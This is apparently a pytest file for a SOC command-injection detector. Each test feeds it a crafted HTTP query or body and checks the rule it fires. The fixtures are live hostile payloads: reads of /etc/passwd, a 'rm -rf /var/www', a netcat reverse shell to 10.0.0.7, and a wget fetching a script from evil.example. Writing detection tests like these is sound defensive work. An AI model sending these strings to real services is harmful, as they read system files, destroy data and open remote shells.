# SOC-EMPLOYEE-SM
# © 2026 Mohamed Abu Al-Saud Izzat. All rights reserved. @A_Y_TR
from conftest import build_parts, hits


def test_semicolon_command(detector):
    assert "cmd-separator-command" in hits(detector, build_parts(path="/ping", query="host=127.0.0.1;cat%20/etc/passwd"))


def test_pipe_command(detector):
    assert "cmd-separator-command" in hits(detector, build_parts(path="/dns", query="name=example.com%20|%20id"))


def test_logical_and_command(detector):
    assert "cmd-separator-command" in hits(detector, build_parts(path="/dns", query="name=example.com%20&&%20whoami"))


def test_subshell(detector):
    assert "cmd-subshell" in hits(detector, build_parts(path="/dns", query="name=$(cat%20/etc/passwd)"))


def test_backtick(detector):
    assert "cmd-backtick" in hits(detector, build_parts(path="/dns", query="name=`id`"))


def test_shell_invocation(detector):
    assert "cmd-shell-invocation" in hits(detector, build_parts(path="/run", query="cmd=bash%20-c%20whoami"))


def test_destructive_command(detector):
    assert "cmd-destructive" in hits(detector, build_parts(path="/run", query="cmd=rm%20-rf%20/var/www"))


def test_reverse_shell(detector):
    assert "cmd-reverse-shell" in hits(detector, build_parts(path="/run", query="x=nc%20-e%20/bin/sh%2010.0.0.7%204443"))


def test_command_in_body(detector):
    assert "cmd-separator-command" in hits(detector, build_parts(path="/tools", method="POST", body="host=127.0.0.1;wget%20http://evil.example/x.sh"))


def test_benign_semicolon(detector):
    assert hits(detector, build_parts(path="/search", query="q=shoes;%20sandals;%20boots")) == set()


def test_benign_pipe_in_text(detector):
    assert hits(detector, build_parts(path="/search", query="q=a%20guide%20to%20bash%20scripting")) == set()
